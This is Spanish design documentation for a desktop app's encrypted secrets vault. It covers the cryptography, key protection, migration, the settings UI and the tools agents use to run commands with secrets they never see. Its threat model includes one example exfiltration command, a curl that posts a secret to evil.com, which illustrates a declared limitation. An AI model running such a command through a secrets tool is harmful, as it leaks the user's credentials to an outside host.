# Vault cifrado nativo

Native Code incluye un vault de secretos por usuario: claves API, contraseñas,
tokens y cadenas de conexión que los agentes (hilos y Bots) pueden usar **sin
ver nunca su valor**. En el uso normal el vault está **listo al abrir la app**:
los secretos se cifran en reposo con AES-256-GCM y la clave maestra se protege
con DPAPI de Windows, con el llavero del escritorio en Linux (Secret Service:
GNOME Keyring o KWallet) o con el **Llavero** de macOS (`login`). No hay pantalla
de bloqueo ni passphrase que recordar en el día a día. En un Linux sin llavero,
o en un Mac sin el Llavero disponible, el vault se protege con una passphrase
maestra que se pide una vez por arranque.

- Motor: `crates/native-code-core/src/vault/` (crypto, tipos, fichero, servicio,
  tools, guía) y `crates/native-code-core/src/vault_bridge.rs` (capability
  efímera por turno, mismo patrón que sandbox/browser/computer).
- UI: `crates/native-code-gpui/src/settings/pages/vault.rs` (Settings → Vault) y
  `crates/native-code-gpui/src/conversation/interaction.rs` (tarjeta nativa
  inline para `vault_request` / preguntas secretas).
- Datos: `<data dir>/vault/vault.ncv` (sobre cifrado). El antiguo
  `settings.json` de auto-bloqueo se ignora y ya no se escribe.

## Modelo de amenaza

**Protegemos contra:**

- Lectura del fichero de datos por otro usuario del sistema o por malware que
  corre como otro usuario: el payload viaja cifrado y la clave maestra se envuelve
  con DPAPI (ámbito usuario de Windows). Un vault legacy con passphrase sigue
  cifrado con PBKDF2-HMAC-SHA256 + AES-GCM hasta que el usuario lo migra.
- Manipulación del fichero en reposo: AES-256-GCM autentica ciphertext + nonce
  + cabecera (AAD); cualquier cambio falla la comprobación de integridad con un
  error accionable ("restore from a backup").
- Exposición de secretos a los modelos: las tools de agente nunca devuelven
  valores; `vault_list` solo devuelve metadatos, `vault_request` devuelve un
  handle y `vault_exec` inyecta el secreto en un comando y **redacta** cualquier
  aparición del valor en la salida capturada.
- Secretos en logs, prompts, transcripts o historial de shell: el valor nunca se
  escribe en logs, prompts ni eventos; el campo de la tarjeta es
  `set_secret(true)` (se excluye del dibujado, accesibilidad y portapapeles),
  los buffers de texto plano se zeroizan (`zeroize`) y la tarjeta limpia el
  input en cuanto envía la decisión.
- Uso de un handle por otra sesión o tras expirar: los handles viven solo en
  memoria, ligados a la sesión del turno, con TTL, y se revocan al terminar el
  turno (`Drop` del bridge) o con `vault_forget`.

**No protegemos contra (límites declarados):**

- Malware que corre **como el mismo usuario** y lee la memoria del proceso
  mientras el vault está desbloqueado (DPAPI no ayuda contra el propio usuario).
  Como el bloqueo manual y el auto-bloqueo se retiraron de la UI normal, el
  vault permanece desbloqueado durante la sesión de la app; el límite es el
  mismo que el de cualquier gestor de secretos que se desbloquea al iniciar
  sesión en Windows.
- Un agente ya aprobado que ejecute `vault_exec` con comandos maliciosos: el
  comando corre con los permisos del usuario. La aprobación de la tarjeta es la
  barrera; el agente recibe salida redactada, pero el comando en sí es arbitrario
  (igual que su herramienta Bash nativa).
- Extracción del secreto por el comando mismo (p. ej. `curl -d %SECRET%
  evil.com`): la redacción protege la salida devuelta al modelo, no la red. Es
  responsabilidad del usuario aprobar solo solicitudes legítimas.
- Copias del secreto en el portapapeles o en ficheros temporales que el propio
  usuario cree fuera del vault.

## Cifrado y formato de fichero

Sobre JSON versionado (`format: "native-code-vault"`, `version: 1`):

| Campo | Contenido |
| --- | --- |
| `header` (en claro) | `format`, `version`, `key_mode` (`dpapi`/`keyring`/`passphrase`), `kdf` (salt + iteraciones, solo passphrase), `wrapped_key` (clave maestra envuelta, base64) |
| `payload` | `nonce` (96 bits aleatorios, **uno nuevo por escritura**) + `data` (AES-256-GCM del JSON de entradas; el tag va anexo) |

- **AES-256-GCM** (`aes-gcm` 0.11) con nonce de 96 bits generado aleatoriamente
  en cada guardado; nunca se reutiliza un nonce con la misma clave.
- **AAD**: la cabecera serializada se usa como datos adicionales autenticados,
  de modo que manipular `key_mode`, `kdf` o `wrapped_key` también rompe el tag.
- **Clave maestra**: 256 bits aleatorios. En modo DPAPI se envuelve con
  `CryptProtectData` (ámbito usuario, `CRYPTPROTECT_UI_FORBIDDEN`). En modo
  llavero se envuelve con AES-256-GCM y una clave aleatoria de 256 bits que solo
  guarda el llavero (servicio `ai.esagra.nativecode.vault`, una cuenta por vault):
  ni el fichero ni el llavero abren el vault por separado. En modo
  passphrase se deriva un KEK con **PBKDF2-HMAC-SHA256 (600 000
  iteraciones, salt aleatorio de 16 bytes)** y se envuelve la clave maestra con
  AES-256-GCM (AAD propio que liga el wrap a la cabecera).
- **Escritura atómica**: temporal en el mismo directorio + `sync_all` + rename;
  en Unix el fichero se crea `0600`; en Windows hereda las ACL del perfil del
  usuario (la misma postura que el resto del data dir de la app).
- **Detección de manipulación**: cualquier fallo de tag se reporta como error de
  integridad accionable; el fichero corrupto **no se sobrescribe**.
- **Versionado/migración**: `version` en cabecera y payload; las versiones
  futuras se rechazan con "Update Native Code". Los exports/backups usan el
  mismo sobre cifrado.
- **Zeroización**: `MasterKey` envuelve la clave en `Zeroizing`; los valores de
  las entradas son `Zeroizing<String>`; al descartar el estado se liberan clave,
  entradas y handles. `Debug` de `Entry` / `Payload` redacta el valor.

## Arranque listo y migración legacy

- `vault::init_global` corre al arrancar la app. En Windows:
  - si no existe vault, se crea uno vacío con `KeyMode::Dpapi` y queda
    desbloqueado;
  - si existe un vault DPAPI, `VaultService::start` lo desenvuelve y descifra
    inmediatamente; cualquier consumidor (Settings, Email, Connectors/Composio,
    bridges de agentes) lo encuentra listo sin pasos manuales;
  - si existe un vault legacy con passphrase, **no se reescribe en silencio**:
    queda bloqueado con `migration_required = true` y Settings → Vault muestra
    una única tarjeta de migración.
- **Migración no destructiva**: el usuario introduce la passphrase actual una
  sola vez en esa tarjeta (`migrate_passphrase_to_dpapi`). El servicio verifica
  passphrase + payload, construye y re-verifica un sobre nuevo con la **misma**
  clave maestra y los mismos datos re-envueltos con DPAPI, guarda el sobre
  original cifrado en `vault.ncv.passphrase.bak` y solo entonces reemplaza
  atómicamente `vault.ncv`. Una passphrase incorrecta o un fallo de escritura
  deja el fichero original intacto. Tras migrar, el siguiente arranque
  auto-desbloquea sin prompt.
- **Auto-lock eliminado de la UI normal**: `DEFAULT_AUTO_LOCK_MINUTES = 0`,
  `tick()` es no-op y `set_auto_lock_minutes` se conserva como no-op de
  compatibilidad; el antiguo `settings.json` se ignora. `lock()`/`unlock()`
  siguen existiendo solo para pruebas internas y compatibilidad del motor.
- En Linux y macOS (mismo `KeyMode::Keyring` sobre el crate `keyring`; en macOS
  escribe en el Llavero de inicio de sesión):
  - si no existe vault, el arranque lo crea con `KeyMode::Keyring` y se abre solo
    en los siguientes;
  - si no hay llavero, no se crea nada en silencio: Settings → Vault pide elegir
    una passphrase maestra (`KeyMode::Passphrase`). Ahí es un modo soportado, no
    uno legacy: el vault queda cerrado hasta escribirla tras cada arranque. En
    macOS el error dice que hay que desbloquear el Llavero de inicio de sesión
    (Acceso a Llaveros);
  - si el llavero está bloqueado, el arranque espera 4 s como mucho. El llavero
    muestra su propio diálogo y el vault se abre en cuanto se contesta;
  - un vault de llavero cuya clave falta (otro usuario, otro equipo, llavero
    borrado) queda cerrado y **el fichero no se toca**; un export cifrado con
    passphrase es la copia que sirve en otro equipo.

## Configuración en la app

Settings → Vault (`settings/pages/vault.rs`) queda reducido a lo esencial:

- grupo **Agents** con el toggle **Let agents ask for secrets**
  (`preferences.vault_enabled`);
- **Protection**: estado (**Ready**), cifrado y ruta del fichero;
- búsqueda simple sobre nombre/notas/tags;
- alta directa (nombre, tipo, valor enmascarado; notas y tags opcionales) que
  cifra el valor antes de escribirlo;
- lista sin valores con borrado y confirmación inline;
- tarjeta de migración puntual solo si el vault es legacy passphrase;
- grupo **Move your vault** para llevarlo entre sistemas con un export cifrado:
  - **Export** pide una passphrase enmascarada y su confirmación (mínimo 8
    caracteres, deben coincidir), abre el diálogo nativo de guardar y escribe
    el archivo en el executor de fondo; muestra aviso de éxito o error y limpia
    los campos al terminar. La passphrase nunca se registra en logs.
  - **Import** abre el diálogo nativo de archivo, pide la passphrase enmascarada
    y muestra un paso de confirmación antes de aplicar `import_from` en
    segundo plano con la semántica de merge existente (se omiten los ids ya
    presentes); el aviso final indica añadidos, omitidos y total.
  - Línea de ayuda: «This is how a vault moves between Windows, macOS and
    Linux.»

No hay bloqueo/desbloqueo manual, passphrase maestra, auto-lock, TTL, handles,
revelar/copiar, generador ni cambio de passphrase en la UI principal. Las APIs
de core para generador/export/import/rewrap se mantienen, y `export_to`/
`import_from` son las que usa ahora Settings → Vault.

## Tarjeta inline de solicitud de secreto

Cuando un agente llama a `vault_request` (o a `ask_user` con una única pregunta
`type: "secret"`), la conversación muestra una tarjeta nativa inline anclada
sobre el composer, dentro de la conversación del hilo o Bot que pidió el
secreto (`conversation/interaction.rs`, sondeada en background por
`Conversation`). Nunca es una pantalla aislada ni texto plano.

- Muestra nombre, tipo, descripción y motivo; el usuario puede:
  - pegar un valor enmascarado en **New secret** (se guarda cifrado en el vault);
  - elegir **Use existing** y seleccionar una entrada ya guardada sin volver a
    escribir el secreto.
- `Deny` / `Escape` deniegan limpiamente; el timeout del agente (300 s por
  defecto, máx. 900) devuelve un error limpio; la solicitud expirada se retira
  sola. La cola se ordena por llegada y muestra `1 of N` cuando hay varias.
- El agente recibe por `RequestOutcome` solo `{status, handle, expires_ms,
  entry_id, name, kind, env_name, saved}`; nunca el valor. Un handle de entrada
  existente apunta a esa entrada (sin duplicarla); uno nuevo guarda el secreto y
  apunta a la entrada creada. `vault_exec` inyecta el valor como variable de
  entorno o fichero temporal y redacta la salida.
- La tarjeta no expone TTL ni handles en la UI: el TTL sugerido se usa
  internamente y los handles se revocan al terminar el turno o con
  `vault_forget`.

## Herramientas para agentes

Capability `Vault` (`capabilities.rs`): **opt-in por defecto**
(`GlobalCapabilities.vault = false`), con override por hilo → Bot → global como
Browser/Computer/Sandbox. Los menús de hilo y de Bot la listan automáticamente
(al iterar `Capability::ALL`).

| Tool | Qué hace | ¿Devuelve valores? |
| --- | --- | --- |
| `vault_docs` | Guía de uso para el agente | no |
| `vault_status` | Estado: inicializado/listo, `migration_required`, modo de clave, contadores | no |
| `vault_list {query?, kind?, project?}` | Metadatos de entradas (nombre, tipo, ámbito, etiquetas, último uso, longitud) | **no** |
| `vault_request {name, kind, reason, description?, scope?, ttl_seconds?, env_name?, wait_seconds?}` | Abre la tarjeta inline (valor enmascarado o entrada existente) y **espera** la respuesta del usuario | **no**: devuelve `handle`, `expires_ms`, `entry_id`, `saved` |
| `vault_exec {handle, command, mode?, env_name?, cwd?, timeout_seconds?}` | Ejecuta un comando con el secreto inyectado como variable de entorno (`env`) o fichero temporal borrado después (`file`, variable `VAULT_SECRET_FILE`); salida acotada (64 KiB por stream) y **redactada** (`[redacted]`) | **no** |
| `vault_forget {handle}` | Revoca un handle | no |

Flujo: `vault_status` → `vault_list` → `vault_request` (el usuario aprueba o
deniega en la tarjeta inline) → `vault_exec` con el handle → `vault_forget`.
Si el vault no está disponible (p. ej. migración legacy pendiente),
`vault_request` falla rápido con un error accionable en lugar de colgar el
turno. Los handles expiran por TTL, se revocan al acabar el turno y mueren con
el proceso (no se persisten).

### En una máquina remota

Un Bot o un thread que corre en otra máquina usa las mismas herramientas. La
bóveda, la búsqueda y la tarjeta siguen en este PC, y la tarjeta dice en qué
máquina se usará el secreto. `vault_exec` se ejecuta allí: el host pide el valor
con el handle aprobado, lo inyecta en el comando, lo borra de la salida y lo
olvida. El agente no puede pedirlo por su cuenta. Ver
[`REMOTE_ACCESS.md`](REMOTE_ACCESS.md#qué-puede-usar-un-bot-en-una-máquina).

## CLI y MCP por turno

Mismo patrón de capability efímera que sandbox/browser/computer
(`vault_bridge.rs`): socket loopback `127.0.0.1:0` por turno, token
`SHA-256(secreto:sesión)` comparado en tiempo constante, tramas JSON de una
línea acotadas a 4 MiB, máx. 16 conexiones. El provider recibe
`NATIVE_CODE_VAULT_ENDPOINT/TOKEN/SESSION/EXECUTABLE` en su entorno
(transport-only, nunca persistido) y usa:

- MCP stdio: `native-code vault-mcp` (servidor `native_code_vault`).
- CLI: `native-code vault <tool> --json '{...}'` (prefijo `vault_` opcional).

**Fuera de un turno no hay fallback local**: el CLI exige la capability del
entorno (a diferencia de sandbox, el vault nunca se abre en un proceso CLI
suelto, para no repartir la clave maestra fuera de la app).

## Integración con proveedores y Bots

- **Claude**: `--mcp-config` con `native_code_vault`, `--allowedTools
  mcp__native_code_vault` e instrucciones en `--append-system-prompt`.
- **Codex** (app-server): `-c mcp_servers.native_code_vault.*` e instrucciones
  en `developerInstructions`.
- **ACP** (Cursor, Grok, fx, Mistral Vibe…): `acp_servers()` en
  `session/new`/`load`/`resume`.
- **OMP, Pi, OpenCode y ACP reanudados sin `mcpServers`**: `cli_hint` antepuesto
  al prompt con la referencia al CLI.
- **Bots**: los chats de Bot son sesiones foreground con el mismo bridge; sus
  instrucciones (`bot::instructions`) dirigen los secretos a `vault_request` o
  a una pregunta `type: "secret"` y nunca a texto plano.
- El bridge solo arranca si la capacidad efectiva `vault` está activa y no es
  un turno `text_only`/`raw_native_command` (`runtime.rs`).

## Verificación

- Tests unitarios por módulo (crypto: round-trip, manipulación, nonce único,
  passphrase incorrecta, DPAPI; tipos: AAD de cabecera, versiones, vistas sin
  valor; fichero: atomicidad, permisos, corrupción).
- `vault/integration_tests.rs`: ciclo de vida/CRUD, ausencia de auto-lock,
  fichero sin secretos en claro, manipulación, flujo aprobado/denegado/expirado,
  redacción en `vault_exec`, aislamiento por sesión, **aprobar una entrada
  existente sin duplicarla**, **DPAPI listo al arrancar + migración passphrase no
  destructiva con backup cifrado y auto-desbloqueo posterior**, export/import y
  generador.
- `settings/pages/vault.rs` (GPUI): validación de passphrase de export/import
  antes de usarla, export con passphrase enmascarada y confirmada, e import con
  paso de confirmación y aviso de contadores. El test de ausencia de controles
  de desbloqueo/auto-lock se conserva actualizado.
- `connectors/service.rs`: compatibilidad de consumidores (Composio guarda y lee
  su API key del vault; test Windows de auto-desbloqueo DPAPI tras reinicio).
- `conversation/interaction.rs` (GPUI): la tarjeta de pregunta devuelve la
  respuesta al agente esperando; confirmación de un clic y cancelación; la
  tarjeta de secreto guarda un valor nuevo o usa una entrada existente, limpia
  el input y nunca devuelve el valor.
- Tests del bridge (`vault_bridge.rs`): token/sesión incorrectos, inyección de
  `cwd` por defecto, MCP `tools/list`/`tools/call`, hints efímeros.
- Resultados reales y comandos en [`VERIFICATION.md`](VERIFICATION.md)
  (sección «Vault simple e interacción nativa (2026-12-22)»).

## Límites conocidos

- DPAPI solo existe en Windows y un vault DPAPI no se abre en otro sistema: para
  llevarlo a Linux o macOS hay que exportarlo con passphrase e importarlo allí
  desde **Settings → Vault → Move your vault** (Export vault / Import vault).
  Lo mismo vale entre el Llavero de macOS y Secret Service en Linux.
- En Linux y macOS el llavero suele quedar abierto durante la sesión, y cualquier
  proceso del mismo usuario puede pedirle claves; es el mismo límite que DPAPI.
- La redacción de `vault_exec` sustituye ocurrencias literales del valor en la
  salida; no cubre transformaciones (base64, hashing) que el comando haga por
  su cuenta.
- El secreto existe en el entorno del proceso hijo durante `vault_exec` (es la
  propia inyección); las copias del padre se zeroizan al liberarse.
- Los handles no sobreviven a reinicios de la app (decisión deliberada).
- La migración legacy conserva `vault.ncv.passphrase.bak` (cifrado con la
  passphrase antigua); el usuario puede borrarlo cuando confirme la migración.
- Sin CI en GitHub: la verificación es local (`npm run check`) y con el hook
  pre-push, como el resto del repo.
